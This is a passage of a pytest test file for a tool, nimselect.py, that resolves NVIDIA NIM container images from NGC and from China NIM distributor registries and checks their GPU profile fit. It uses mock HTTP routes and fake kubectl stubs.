    rid = "nim/deepseek-ai/deepseek-r1-distill-llama-8b"
    tags = ["1.8.0-RTX", "1.5.2", "1", "latest", "1.5"]
    repo = {"name": rid.rsplit("/", 1)[-1], "tags": tags, "latestTag": "1.8.0-RTX"}
    routes = {
        f"/v2/repos/{rid}": (200, repo),
        f"/v2/repos/{rid}/images": FORBIDDEN,
        meta_key(rid, "1.5.2"): FITS,
        meta_key(rid, "1.8.0-RTX"): OTHER_GPU,
    }
    code, payload, _ = run_select(tmp_path, routes, rid, "--tag", "1")
    assert code == 0, payload
    facts = payload["facts"]
    assert considered(payload) == [("1.5.2", "requested", "published", "unknown")]
    assert facts["handoff"]["image"] == f"nvcr.io/{rid}:1.5.2"
    assert facts["image_choice"]["reason"] == (
        "the build `1` stands for; its fit could not be confirmed"
    )
    assert any("replaced by 1.5.2" in note for note in facts["notes"])


def test_the_handoff_names_the_backend(tmp_path: Path) -> None:
    """nim-tune tunes vLLM NIMs only: the hand-off says which backend the profile uses."""
    trt = {**profile("trt"), "inference_backend": "tensorrt_llm"}
    handoff = fit_profiles(tmp_path, write_env(tmp_path, h100_env()), trt)["facts"]["handoff"]
    assert (handoff["model_profile"], handoff["backend"]) == ("trt", "tensorrt_llm")


@pytest.mark.parametrize(
    ("tags", "latest", "tag", "source", "what"),
    [
        (["latest"], "latest", "latest", "latest_tag_field", "is not a version"),
        (
            ["1.2", "1.1.0", "latest"],
            "latest",
            "1.2",
            "newest_version",
            "is an alias with no build",
        ),
    ],
)
def test_resolve_warns_when_no_build_can_be_pinned(
    tags: list[str], latest: str, tag: str, source: str, what: str
) -> None:
    """The hard rule to pin a version tag: a tag that can move to another build cannot pin a
    profile; the user decides."""
    rid = "nim/acme/moving"
    repo = {"name": "moving", "tags": tags, "latestTag": latest}
    with serve({f"/v2/repos/{rid}": (200, repo)}) as server:
        code, payload = run_cli("nimselect.py", "resolve", rid, env=ngc_env(server))
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["tag"], facts["tag_source"]) == (tag, source)
    [warning] = [w for w in facts["warnings"] if "cannot be pinned" in w]
    assert what in warning and "Ask the user before the hand-off" in warning
    with serve({f"/v2/repos/{rid}": (200, {**repo, "tags": ["1.2.0", *tags]})}) as server:
        code, payload = run_cli("nimselect.py", "resolve", rid, env=ngc_env(server))
    assert code == 0, payload
    assert not any("cannot be pinned" in w for w in payload["facts"]["warnings"])


@pytest.mark.parametrize("command", [["nimselect.py", "inspect"], ["env_inspect.py"]])
def test_inspect_k8s_rejects_host_options_and_a_cluster_without_gpus(
    tmp_path: Path, command: list[str]
) -> None:
    """Both command lines check and answer alike: a host option is bad input to fix, and a
    cluster with no schedulable GPU node asks the user."""
    script, *sub = command
    flags = [*sub, "--target", "k8s", "--context", "c", "--namespace", "n"]
    for option in (["--gpus", "0,1"], ["--cache-dir", str(tmp_path)]):
        code, payload = run_cli(script, *flags, *option, env=kube_tools(tmp_path))
        assert code == 2, payload
        error = payload["errors"][0]
        assert (payload["next"], error["code"]) == ("fix_errors", "bad_input")
        assert option[0] in error["message"]
    cpu_only = tmp_path / "nodes.json"
    node = {
        "metadata": {"labels": {"kubernetes.io/arch": "amd64"}},
        "spec": {},
        "status": {
            "allocatable": {"cpu": "8", "memory": "32Gi"},
            "conditions": [{"type": "Ready", "status": "True"}],
        },
    }
    cpu_only.write_text(json.dumps({"items": [node]}), encoding="utf-8")
    cpu_tools = tmp_path / "cpu-only"
    cpu_tools.mkdir()
    fake_tool(
        cpu_tools,
        "kubectl",
        f'case "$*" in\n{KUBE_CONTEXTS}  *resourcequota*) echo \'{{"items": []}}\' ;;\n'
        f"  *nodes*) cat '{cpu_only}' ;;\nesac\n",
    )
    code, payload = run_cli(script, *flags, env={"PATH": on_path(cpu_tools)})
    assert code == 3, payload
    assert (payload["next"], payload["errors"][0]["code"]) == ("ask_user", "no_gpus")


def test_select_on_kubernetes_with_hidden_gpus_asks_for_whole_gpus(tmp_path: Path) -> None:
    hidden = h100_env(
        target="k8s",
        gpus_known=False,
        groups=[],
        conditions=[{"code": "gpus_partitioned", "message": "1 GPU node(s) use MIG"}],
    )
    code, payload, requested = run_select(tmp_path, select_routes({}), env=hidden)
    assert code == 3
    error = payload["errors"][0]
    assert error["code"] == "gpus_unknown" and "--gpus" not in error["fix"]
    assert "context" in error["fix"] and requested == []


# --- China NIM distributors (CNDs) ------------------------------------------------------------

LICHAN_REPO = "io.chancloud.com/cnd/qwen/qwen3.5-35b-a3b"
LICHAN_IMAGE = f"{LICHAN_REPO}:1.0.0"
LICHAN_REPO_36 = "io.chancloud.com/cnd/qwen/qwen3.6-27b"
LICHAN_HARBOR = "/api/v2.0/projects/cnd/repositories/qwen%252Fqwen3.5-35b-a3b/artifacts"
QWEN35_NGC = f"nvcr.io/{QWEN35_ID}:1.7.0-variant"
QWEN35_RTX_ID = f"{QWEN35_ID}-rtx"
QWEN36_ID = "nim/qwen/qwen3.6-27b"
TGC = "/tgc/api/resources"
TGCR_REPO = "tgcr-gz.turing-agi.com/public/qwen/qwen3.6-27b"
TGCR_HARBOR = "/api/v2.0/projects/public/repositories/qwen%252Fqwen3.6-27b/artifacts"
TURINGCM = "/server/resource/nimImages"
TURINGCM_HARBOR = "/api/v2.0/projects/qwen/repositories/qwen3.6-27b/artifacts"
TURINGCM_CHILD = "sha256:efd6e93849fa23ee07f46e79bbb4d55a513d97d3537311b60b310805f97a3986"
LOGIN = (401, {"errors": [{"code": "UNAUTHORIZED", "message": "unauthorized"}]})


def cnd_fixture(name: str) -> Any:
    return fixture_json("cnd", name)


def harbor_image(
    tags: Iterable[str] = ("1.0.0", "1.0", "1", "latest"), arch: str = "amd64", **labels: str
) -> dict[str, Any]:
    """A Harbor artifact with com.nvidia.nim.* labels (`version`, `ngc_url`)."""
    named = {f"com.nvidia.nim.{key}": value for key, value in labels.items()}
    return {
        "digest": "sha256:" + "5" * 64,
        "extra_attrs": {"architecture": arch, "config": {"Labels": named}},
        "tags": [{"name": tag} for tag in tags],
    }


def qwen35_ngc(metadata: Any = None, archs: list[str] | None = None) -> dict[str, Any]:
    """NGC's nim/qwen/qwen3.5-35b-a3b (tags latest, 1.7.0-variant, 1.7, 1), its image list and
    the metadata of 1.7.0-variant (default: the real document, 4 GPU-agnostic profiles)."""
    variants = [{"os": "linux", "architecture": a} for a in archs or BOTH]
    images = [
        {"tag": t, "digest": "sha256:q35", "architectureVariants": variants} for t in QWEN35_TAGS
    ]
    published = (200, fixture_json("ngc", "metadata-qwen3.5-35b-a3b-1.7.0-variant.json"))
    return {
        f"/v2/repos/{QWEN35_ID}": (200, {"name": "qwen3.5-35b-a3b", "tags": QWEN35_TAGS}),
        f"/v2/repos/{QWEN35_ID}/images": (200, {"images": images}),
        meta_key(QWEN35_ID, "1.7.0-variant"): metadata or published,
    }


def lichan_routes(artifact: Any = None, metadata: Any = None) -> dict[str, Any]:
    """The lichan qwen3.5-35b-a3b image (default: its real artifact, version label 1.7.0-variant
    and a staging ngc_url) and the NGC build its label names."""
    image = artifact or cnd_fixture("lichan-artifact-qwen3.5-35b-a3b-1.0.0.json")
    return {
        f"{LICHAN_HARBOR}/1.0.0": (200, image),
        LICHAN_HARBOR: (200, cnd_fixture("lichan-artifacts-qwen3.5-35b-a3b.json")),
        **qwen35_ngc(metadata),
    }


def tgcr_routes() -> dict[str, Any]:
    """tgcr's Harbor answering 401 (as it does without a login), the TGC catalog's Qwen3.6-27B
    items and NGC's nim/qwen/qwen3.6-27b, whose image list is not public (its record names the
    architectures of the image tagged latest, amd64)."""
    return {
        TGCR_HARBOR: LOGIN,
        f"{TGCR_HARBOR}/latest": LOGIN,
        f"{TGCR_HARBOR}/1.0": LOGIN,
        TGC: (200, cnd_fixture("tgc-search-qwen3.6-27b.json")),
        f"{TGC}/100341": (200, cnd_fixture("tgc-detail-qwen3.6-27b.json")),
        f"{TGC}/100339": (200, cnd_fixture("tgc-detail-qwen3.6-27b-fp8.json")),
        f"{TGC}/100340": (200, cnd_fixture("tgc-detail-qwen3.6-27b-fp8-dgx-spark.json")),
        f"/v2/repos/{QWEN36_ID}": (
            200,
            {
                "name": "qwen3.6-27b",
                "tags": ["latest", "1.7.0-variant"],
                "latestTag": "latest",
                "latestArchitectureVariants": [{"os": "linux", "architecture": "amd64"}],
            },
        ),
        f"/v2/repos/{QWEN36_ID}/images": FORBIDDEN,
        meta_key(QWEN36_ID, "1.7.0-variant"): FITS,
    }


def turingcm_routes() -> dict[str, Any]:
    """The TuringCM catalog's Qwen3.6-27B and its Harbor image: an index whose image carries no
    NIM label (all real)."""
    index = cnd_fixture("turingcm-artifacts-qwen3.6-27b.json")
    return {
        f"{TURINGCM}/simple-list": (200, cnd_fixture("turingcm-simple-list.json")),
        f"{TURINGCM}/getNimImagesById?id=-20": (
            200,
            cnd_fixture("turingcm-detail-qwen3.6-27b.json"),
        ),
        TURINGCM_HARBOR: (200, index),
        f"{TURINGCM_HARBOR}/1.0": (200, index[0]),
        f"{TURINGCM_HARBOR}/{TURINGCM_CHILD}": (
            200,
            cnd_fixture("turingcm-child-qwen3.6-27b.json"),
        ),
    }


def run_cnd(
    tmp_path: Path, routes: dict[str, Any], *args: str, env: dict[str, Any] | None = None
) -> tuple[int, dict[str, Any], list[str]]:
    """Run nimselect.py with NGC, the catalogs and the Harbor hosts all served from `routes`."""
    if args[0] in ("fit", "select"):
        args = (*args, "--env", str(write_env(tmp_path, env or h100_env())))
    with serve(routes) as server:
        root = server.base.removesuffix("/v2")
        hosts = {"TEST_HARBOR_BASE": root, "TEST_TGC_BASE": root, "TEST_TURINGCM_BASE": root}
        code, payload = run_cli("nimselect.py", *args, env=ngc_env(server, **hosts))
        requested = list(server.requests)
    return code, payload, requested


def test_resolve_a_lichan_image_maps_by_its_version_label(tmp_path: Path) -> None:
    code, payload, requested = run_cnd(tmp_path, lichan_routes(), "resolve", LICHAN_IMAGE)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["source"], facts["mapping"], facts["image"], facts["ngc_image"]) == (
        "lichan",
        "version_label",
        LICHAN_IMAGE,
        QWEN35_NGC,
    )
    assert (facts["resource_id"], facts["tag"], facts["cnd_tag"], facts["pinned"]) == (
        QWEN35_ID,
        "1.7.0-variant",
        "1.0.0",
        True,
    )
    assert facts["architectures"] == ["amd64"] and facts["cnd_architectures"] == ["amd64"]
    # the staging ngc_url label is not used; the repository comes from the path, with a warning
    [staging] = [item for item in facts["mappings_tried"] if item["mapping"] == "ngc_url"]
    assert "example-org" in staging["value"] and "not a public NGC NIM image" in staging["problem"]
    assert any("taken from the path" in w for w in facts["warnings"])
    assert any("Not used" in n and "example-org" in n for n in facts["notes"])
    assert not any("same name" in w for w in facts["warnings"])  # never the mirror rule
    assert requested[0] == f"{LICHAN_HARBOR}/1.0.0?with_label=true"
    assert not any(path.startswith(SEARCH_PATH) for path in requested)


def test_select_a_lichan_image_hands_off_that_image_never_nvcr(tmp_path: Path) -> None:
    code, payload, _ = run_cnd(tmp_path, lichan_routes(), "select", LICHAN_IMAGE)
    assert code == 0, payload
    # its 4 profiles are GPU-agnostic, with no memory minimum: unknown on the H100 NVL
    assert (payload["state"], payload["next"]) == ("unknown", "ask_user")
    facts = payload["facts"]
    assert facts["best_unconfirmed"]["reasons"] == ["gpu_not_tested", "vram_not_recorded"]
    assert facts["handoff"]["image"] == LICHAN_IMAGE
    assert facts["handoff"]["verdict"] == "unknown"
    assert facts["image_choice"] == {
        "image": LICHAN_IMAGE,
        "kind": "requested",
        "reason": "the image you named; its fit could not be confirmed",
    }
    [entry] = facts["images_considered"]
    assert (entry["image"], entry["ngc_image"]) == (LICHAN_IMAGE, QWEN35_NGC)
    assert any("other tags of it" in note for note in facts["notes"])
    # with a profile for this GPU it fits, and the hand-off is still the lichan image
    code, payload, _ = run_cnd(tmp_path, lichan_routes(metadata=FITS), "select", LICHAN_IMAGE)
    assert code == 0, payload
    assert (payload["state"], payload["next"]) == ("fits", "confirm_with_user")
    assert payload["facts"]["handoff"]["image"] == LICHAN_IMAGE
    assert payload["facts"]["ngc_image"] == QWEN35_NGC


def test_fit_a_lichan_image_hands_off_that_image(tmp_path: Path) -> None:
    code, payload, _ = run_cnd(tmp_path, lichan_routes(metadata=FITS), "fit", LICHAN_IMAGE)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["handoff"]["image"], facts["ngc_image"], facts["mapping"]) == (
        LICHAN_IMAGE,
        QWEN35_NGC,
        "version_label",
    )


def test_a_public_ngc_url_label_comes_first(tmp_path: Path) -> None:
    labels = harbor_image(ngc_url=f"nvcr.io/{QWEN35_RTX_ID}:1.7.0", version="1.7.0-variant")
    routes = lichan_routes(labels)
    rtx = {"name": "qwen3.5-35b-a3b-rtx", "tags": ["1.7.0"]}
    routes.update(
        {
            f"/v2/repos/{QWEN35_RTX_ID}": (200, rtx),
            f"/v2/repos/{QWEN35_RTX_ID}/images": images_body({"1.7.0": ["amd64"]}),
        }
    )
    code, payload, _ = run_cnd(tmp_path, routes, "resolve", LICHAN_IMAGE)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["mapping"], facts["ngc_image"]) == ("ngc_url", f"nvcr.io/{QWEN35_RTX_ID}:1.7.0")
    assert not any("taken from the path" in w for w in facts["warnings"])
    # NGC lacks that image: the version label is used instead, and the miss is recorded
    del routes[f"/v2/repos/{QWEN35_RTX_ID}"]
    code, payload, _ = run_cnd(tmp_path, routes, "resolve", LICHAN_IMAGE)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["mapping"], facts["ngc_image"]) == ("version_label", QWEN35_NGC)
    assert facts["mappings_tried"][0]["problem"] == f"NGC has no public repository {QWEN35_RTX_ID}"


def test_an_ngc_url_with_a_moving_tag_warns(tmp_path: Path) -> None:
    labels = harbor_image(ngc_url=f"nvcr.io/{QWEN35_ID}:1.7")
    code, payload, _ = run_cnd(tmp_path, lichan_routes(labels), "resolve", LICHAN_IMAGE)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["mapping"], facts["tag"], facts["tag_source"]) == (
        "ngc_url",
        "1.7.0-variant",
        "alias_replaced",
    )
    assert any("moving NGC tag 1.7" in w for w in facts["warnings"])


def test_an_architecture_clash_is_named_and_maps_nothing(tmp_path: Path) -> None:
    spark = harbor_image(arch="arm64", version="1.7.0-variant")
    routes = {**lichan_routes(spark), **qwen35_ngc(archs=["amd64"])}
    code, payload, requested = run_cnd(tmp_path, routes, "select", LICHAN_IMAGE)
    assert code == 3, payload
    assert (payload["state"], payload["next"]) == ("ngc_build_unknown", "ask_user")
    error = payload["errors"][0]
    assert error["code"] == "ngc_build_unknown" and "architecture clash" in error["message"]
    assert error["fix"] == nimselect.NGC_BUILD_UNKNOWN_FIX
    assert payload["facts"]["image"] == LICHAN_IMAGE
    assert not any(path.startswith(METADATA_PATH) for path in requested)


def test_a_tgcr_image_maps_through_the_tgc_catalog_and_latest_is_never_handed_off(
    tmp_path: Path,
) -> None:
    code, payload, requested = run_cnd(
        tmp_path, tgcr_routes(), "select", "qwen3.6-27b", "--source", "tgcr"
    )
    assert code == 0, payload
    facts = payload["facts"]
    assert (payload["state"], payload["next"]) == ("fits", "ask_user")
    assert (facts["source"], facts["mapping"], facts["ngc_image"]) == (
        "tgcr",
        "ngc_url",
        f"nvcr.io/{QWEN36_ID}:1.7.0-variant",
    )
    assert (facts["image"], facts["pinned"]) == (f"{TGCR_REPO}:latest", False)
    assert facts["handoff"]["image"] is None
    [latest] = [w for w in facts["warnings"] if "listed only as latest" in w]
    assert "never hand off latest" in latest and "sha256:9bfb" in latest
    assert "--nim-version" in latest
    assert any("needs a login on tgcr.turing-agi.com" in n for n in facts["notes"])
    assert f"{TGC}?page=1&size=100&search=qwen3.6-27b" in requested


def test_a_tgcr_tag_the_catalog_does_not_list_needs_the_users_version(tmp_path: Path) -> None:
    image = f"{TGCR_REPO}:1.0"
    code, payload, _ = run_cnd(tmp_path, tgcr_routes(), "resolve", image)
    assert code == 3, payload
    error = payload["errors"][0]
    assert (payload["state"], error["code"]) == ("ngc_build_unknown", "ngc_build_unknown")
    assert "needs a login" in error["message"] and "--nim-version" in error["fix"]
    assert payload["facts"]["image"] == image
    # the user gives the image's NGC version: mapped as user_version, and handed off as named
    code, payload, _ = run_cnd(
        tmp_path, tgcr_routes(), "select", image, "--nim-version", "1.7.0-variant"
    )
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["mapping"], facts["ngc_image"]) == (
        "user_version",
        f"nvcr.io/{QWEN36_ID}:1.7.0-variant",
    )
    assert facts["handoff"]["image"] == image and payload["next"] == "confirm_with_user"
    assert any("the version the user gave" in w for w in facts["warnings"])
    # nothing anonymous shows that tag: the user confirms it exists before the hand-off
    assert any(
        w.startswith("The tag 1.0 could not be checked") and "before the hand-off" in w
        for w in facts["warnings"]
    )


def test_turingcm_name_with_no_labels_is_ngc_build_unknown(tmp_path: Path) -> None:
    code, payload, requested = run_cnd(
        tmp_path, turingcm_routes(), "select", "qwen3.6-27b", "--source", "turingcm"
    )
    assert code == 3, payload
    assert (payload["state"], payload["next"]) == ("ngc_build_unknown", "ask_user")
    facts = payload["facts"]
    # the newest image's pinned tag, for a rerun with --nim-version
    assert facts["image"] == "resource.turingcm.com/qwen/qwen3.6-27b:1.0"
    assert facts["source"] == "turingcm" and facts["mapping"] is None
    assert "has a label, catalog entry or version" in payload["errors"][0]["message"]
    # never the NGC image with the same name: NGC is not even asked
    assert not any(path.startswith("/v2/") for path in requested)
    assert f"{TURINGCM}/getNimImagesById?id=-20" in requested


def test_the_newest_cnd_tag_with_a_build_is_taken_when_none_is_named(tmp_path: Path) -> None:
    code, payload, _ = run_cnd(tmp_path, lichan_routes(), "resolve", LICHAN_REPO)
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["image"], facts["cnd_tag_source"]) == (LICHAN_IMAGE, "newest_with_build")
    assert any(n.startswith("No tag was named: " + LICHAN_IMAGE) for n in facts["notes"])
    # select takes the repository resolve names, as it takes the resource id on NGC
    assert facts["cnd_repository"] == LICHAN_REPO
    code, payload, _ = run_cnd(tmp_path, lichan_routes(), "select", facts["cnd_repository"])
    assert code == 0, payload
    assert payload["facts"]["image_choice"]["kind"] == "newest"
    assert payload["facts"]["image_choice"]["reason"].startswith("the newest Lichan image")
    assert payload["facts"]["handoff"]["image"] == LICHAN_IMAGE
    # the newest image has no label: an older one with a build is taken, and the note says so
    routes = lichan_routes()
    routes[LICHAN_HARBOR] = (
        200,
        [
            harbor_image(tags=("2.0.0", "latest")),
            harbor_image(tags=("1.0.0",), version="1.7.0-variant"),
        ],
    )
    code, payload, _ = run_cnd(tmp_path, routes, "select", f"{LICHAN_REPO}:latest")
    assert code == 0, payload
    facts = payload["facts"]
    assert facts["image"] == LICHAN_IMAGE and facts["image_choice"]["kind"] == "newest"
    assert any("1 newer image(s)" in n and n.startswith("The tag latest") for n in facts["notes"])
    assert facts["handoff"]["image"] == LICHAN_IMAGE


def test_a_moving_cnd_tag_is_handed_off_as_its_most_specific_tag(tmp_path: Path) -> None:
    routes = lichan_routes()
    routes[f"{LICHAN_HARBOR}/1"] = routes[f"{LICHAN_HARBOR}/1.0.0"]
    code, payload, _ = run_cnd(tmp_path, routes, "select", f"{LICHAN_REPO}:1")
    assert code == 0, payload
    facts = payload["facts"]
    assert facts["handoff"]["image"] == LICHAN_IMAGE
    assert any("same image as" in n for n in facts["notes"])


@pytest.mark.parametrize(
    ("args", "code"),
    [
        (["resolve", LICHAN_IMAGE, "--source", "ngc"], "source_conflict"),
        (
            ["resolve", f"nvcr.io/{QWEN35_ID}:1.7.0-variant", "--source", "lichan"],
            "source_conflict",
        ),
        (["select", LICHAN_IMAGE, "--source", "turingcm"], "source_conflict"),
        (["resolve", LICHAN_IMAGE, "--tag", "2.0.0"], "tag_conflict"),
        (["resolve", "meta/llama-3.1-8b-instruct", "--nim-version", "2.1.4"], "bad_input"),
        (["resolve", LICHAN_REPO, "--nim-version", "1.7.0-variant"], "bad_input"),
        (["resolve", LICHAN_IMAGE, "--nim-version", "latest"], "bad_input"),
        (["resolve", "io.chancloud.com/qwen3.5:1.0.0"], "bad_model_ref"),
    ],
)
def test_cnd_input_errors(tmp_path: Path, args: list[str], code: str) -> None:
    exit_code, payload, requested = run_cnd(tmp_path, {}, *args)
    assert exit_code == 2, payload
    assert payload["errors"][0]["code"] == code
    assert requested == []


def test_a_missing_cnd_tag_is_tag_not_found(tmp_path: Path) -> None:
    routes = {f"{LICHAN_HARBOR}/9.9.9": (404, cnd_fixture("lichan-404.json"))}
    code, payload, _ = run_cnd(tmp_path, routes, "resolve", f"{LICHAN_REPO}:9.9.9")
    assert code == 3, payload
    assert (payload["next"], payload["errors"][0]["code"]) == ("ask_user", "tag_not_found")


def test_a_cnd_that_does_not_answer_is_an_external_failure(tmp_path: Path) -> None:
    # conftest points the Harbor hosts and catalogs at a closed port
    with serve(qwen35_ngc()) as server:
        code, payload = run_cli("nimselect.py", "resolve", LICHAN_IMAGE, env=ngc_env(server))
    assert code == 4, payload
    error = payload["errors"][0]
    assert (payload["next"], error["code"]) == ("fix_errors", "cnd_unreachable")
    assert "never switch to NGC or another China NIM distributor on your own" in error["fix"]


def test_a_name_no_cnd_catalog_lists_never_falls_back_to_ngc(tmp_path: Path) -> None:
    routes = {
        **turingcm_routes(),
        SEARCH_PATH: (200, fixture_json("ngc", "search-llama.json")),
        **repo_routes(),
    }
    # TuringCM lists llama-3.1-8b-instruct, but not llama-3.3-70b-instruct
    code, payload, requested = run_cnd(
        tmp_path, routes, "resolve", "llama-3.3-70b-instruct", "--source", "turingcm"
    )
    assert code == 3, payload
    error = payload["errors"][0]
    assert error["code"] == "model_not_found" and "TuringCM" in error["message"]
    assert payload["next"] == "ask_user"
    # the other two CNDs are offered, not searched; NGC is not asked either
    assert payload["facts"]["other_sources"] == ["tgcr", "lichan"]
    assert "TGC (--source tgcr) or Lichan (--source lichan)" in error["fix"]
    assert not any(path.startswith("/v2/") for path in requested)
    assert all(path.startswith(TURINGCM) for path in requested)


def test_a_model_lichan_lacks_offers_tgc_and_turingcm(tmp_path: Path) -> None:
    routes = {
        "/api/v2.0/projects/cnd/repositories": (200, cnd_fixture("lichan-repositories.json")),
        **tgcr_routes(),
        **turingcm_routes(),
    }
    # TGC and TuringCM list qwen3.6-27b; Lichan does not, and only Lichan is searched
    code, payload, requested = run_cnd(
        tmp_path, routes, "select", "qwen3.6-27b", "--source", "lichan"
    )
    assert code == 3, payload
    assert (payload["state"], payload["next"]) == ("select", "ask_user")
    error = payload["errors"][0]
    assert error["code"] == "model_not_found" and "Lichan" in error["message"]
    assert payload["facts"]["other_sources"] == ["tgcr", "turingcm"]
    assert requested == ["/api/v2.0/projects/cnd/repositories?page_size=100&page=1"]


@pytest.mark.parametrize("image", [f"{LICHAN_REPO_36}", f"{LICHAN_REPO_36}:1.0"])
def test_an_image_on_a_cnd_without_its_repository_is_not_found(tmp_path: Path, image: str) -> None:
    missing = "/api/v2.0/projects/cnd/repositories/qwen%252Fqwen3.6-27b/artifacts"
    routes = {
        missing: (200, []),
        f"{missing}/1.0": (404, cnd_fixture("lichan-404-repository.json")),
        "/api/v2.0/projects/cnd/repositories": (200, cnd_fixture("lichan-repositories.json")),
    }
    code, payload, requested = run_cnd(tmp_path, routes, "resolve", image)
    assert code == 3, payload
    error = payload["errors"][0]
    assert (payload["next"], error["code"]) == ("ask_user", "model_not_found")
    assert payload["facts"]["other_sources"] == ["tgcr", "turingcm"]
    assert payload["facts"]["query"] == "qwen3.6-27b"  # the name to search another CND with
    assert not any(path.startswith("/v2/") for path in requested)


def test_a_cnd_image_listed_only_as_latest_with_no_build_asks_for_its_tag(tmp_path: Path) -> None:
    # Qwen3.6-27B-FP8 on TGC: one image tag, latest, with no ngc_url; its Harbor needs a login
    routes = {
        **tgcr_routes(),
        "/api/v2.0/projects/public/repositories/qwen%252Fqwen3.6-27b-fp8/artifacts": LOGIN,
    }
    code, payload, requested = run_cnd(
        tmp_path, routes, "select", "qwen3.6-27b-fp8", "--source", "tgcr"
    )
    assert code == 3, payload
    error = payload["errors"][0]
    assert (payload["state"], error["code"]) == ("ngc_build_unknown", "ngc_build_unknown")
    # no tag but latest is known: the user gives the image's own tag with its NGC version
    assert payload["facts"]["image"] == "tgcr-gz.turing-agi.com/public/qwen/qwen3.6-27b-fp8"
    assert error["fix"] == nimselect.NGC_BUILD_UNKNOWN_LATEST_FIX
    assert not any(path.startswith("/v2/") for path in requested)


def test_cnd_without_ngc_metadata_offers_no_ngc_tags(tmp_path: Path) -> None:
    routes = lichan_routes(metadata=(404, {}))
    for command in ("select", "fit"):
        code, payload, _ = run_cnd(tmp_path, routes, command, LICHAN_IMAGE)
        assert code == 3, payload
        error = payload["errors"][0]
        assert (error["code"], error["fix"]) == ("no_metadata", nimselect.CND_NO_METADATA_FIX)
        assert QWEN35_NGC in error["message"]
        assert "tags_to_try" not in payload["facts"]


GLM51 = "tgcr-gz.turing-agi.com/public/z-ai/glm5_1:1.0"
GLM51_ID = "nim/zai-org/glm-51"
GLM_HARBOR = "/api/v2.0/projects/public/repositories/z-ai%252F{}/artifacts"


def glm_routes() -> dict[str, Any]:
    """TGC's GLM-5.1, whose name does not hold its image path (z-ai/glm5_1): a search for glm5_1
    finds nothing, so every item is read (real answers, the list trimmed); tgcr's Harbor answering
    401; and NGC's nim/zai-org/glm-51, the build the catalog names."""
    return {
        TGC: (200, cnd_fixture("tgc-search-glm5_1.json")),
        f"{TGC}?page=1&size=100": (200, cnd_fixture("tgc-list-glm.json")),
        f"{TGC}/100332": (200, cnd_fixture("tgc-detail-glm-5.1.json")),
        f"{TGC}/100301": (200, cnd_fixture("tgc-detail-glm-5.json")),
        GLM_HARBOR.format("glm5_1"): LOGIN,
        f"{GLM_HARBOR.format('glm5_1')}/1.0": LOGIN,
        GLM_HARBOR.format("glm9"): LOGIN,
        f"/v2/repos/{GLM51_ID}": (200, {"name": "glm-51", "tags": ["1.8.0-turbo", "latest"]}),
        f"/v2/repos/{GLM51_ID}/images": images_body({"1.8.0-turbo": ["amd64"]}),
        meta_key(GLM51_ID, "1.8.0-turbo"): FITS,
    }


def test_a_tgcr_image_named_by_its_path_maps_through_the_catalog(tmp_path: Path) -> None:
    # the image a name search finds, and its repository (select after resolve), both map
    for args in (["resolve", GLM51], ["select", GLM51.rsplit(":", 1)[0]]):
        code, payload, requested = run_cnd(tmp_path, glm_routes(), *args)
        assert code == 0, payload
        facts = payload["facts"]
        assert (facts["mapping"], facts["ngc_image"], facts["image"]) == (
            "ngc_url",
            f"nvcr.io/{GLM51_ID}:1.8.0-turbo",
            GLM51,
        )
        assert f"{TGC}?page=1&size=100" in requested  # every item: no name holds glm5_1
    assert payload["facts"]["handoff"]["image"] == GLM51


def test_a_tgcr_repository_no_catalog_item_lists_is_not_called_latest(tmp_path: Path) -> None:
    code, payload, _ = run_cnd(
        tmp_path, glm_routes(), "select", "tgcr-gz.turing-agi.com/public/z-ai/glm9"
    )
    assert code == 3, payload
    error = payload["errors"][0]
    assert error["code"] == "ngc_build_unknown"
    assert error["message"].endswith("the TGC catalog lists no image of it")
    assert error["fix"] == nimselect.NGC_BUILD_UNKNOWN_NO_TAG_FIX


def test_a_turingcm_name_takes_the_image_it_names_and_says_the_spark_build_was_not_checked(
    tmp_path: Path,
) -> None:
    # llama-3.1-8b-instruct: the deploy text names the arm64 DGX Spark build first (real)
    harbor = "/api/v2.0/projects/nim/repositories/llama-3.1-8b-instruct/artifacts"
    routes = {
        f"{TURINGCM}/simple-list": (200, cnd_fixture("turingcm-simple-list.json")),
        f"{TURINGCM}/getNimImagesById?id=5": (
            200,
            cnd_fixture("turingcm-detail-llama-3.1-8b-instruct.json"),
        ),
        harbor: (200, [harbor_image(tags=("latest",), version="1.15.3")]),
    }
    code, payload, requested = run_cnd(
        tmp_path, routes, "resolve", "llama-3.1-8b-instruct", "--source", "turingcm"
    )
    assert code == 3, payload
    facts, error = payload["facts"], payload["errors"][0]
    assert facts["cnd_repository"] == "resource.turingcm.com/nim/llama-3.1-8b-instruct"
    spark = "resource.turingcm.com/megacube/llama-3.1-8b-instruct-dgx-spark:latest"
    assert any(f"also names {spark}" in note for note in facts["notes"])
    assert not any("megacube" in path for path in requested)
    # its path names no NGC TEAM/REPO (nim/llama-3.1-8b-instruct): no --nim-version to offer
    assert error["code"] == "ngc_build_unknown" and "names no TEAM/REPO" in error["fix"]
    assert "Do not ask for the image's NGC version" in error["fix"]


def test_a_cnd_image_of_unknown_arch_never_takes_a_multi_arch_builds_archs(
    tmp_path: Path,
) -> None:
    # Qwen3.6-35B-A3B-DGX-Spark on TGC gives no arch; its NGC build is amd64 and arm64
    rid = "nim/qwen/qwen3.6-35b-a3b"
    items = [{"id": 100336, "name": "Qwen3.6-35B-A3B-DGX-Spark"}]
    routes = {
        TGC: (200, {"code": 200, "data": {"items": items, "total": 1}}),
        f"{TGC}/100336": (200, cnd_fixture("tgc-detail-qwen3.6-35b-a3b-dgx-spark.json")),
        "/api/v2.0/projects/public/repositories/qwen%252Fqwen3.6-35b-a3b-spark/artifacts": LOGIN,
        f"/v2/repos/{rid}": (200, {"name": "qwen3.6-35b-a3b", "tags": ["1.7.0-variant"]}),
        f"/v2/repos/{rid}/images": images_body({"1.7.0-variant": BOTH}),
        meta_key(rid, "1.7.0-variant"): FITS,
    }
    code, payload, _ = run_cnd(
        tmp_path, routes, "select", "qwen3.6-35b-a3b-dgx-spark", "--source", "tgcr"
    )
    assert code == 0, payload
    facts = payload["facts"]
    assert (facts["cnd_architectures"], facts["ngc_architectures"]) == (None, BOTH)
    assert payload["state"] == "unknown"
    assert "arch_not_recorded" in facts["best_unconfirmed"]["reasons"]
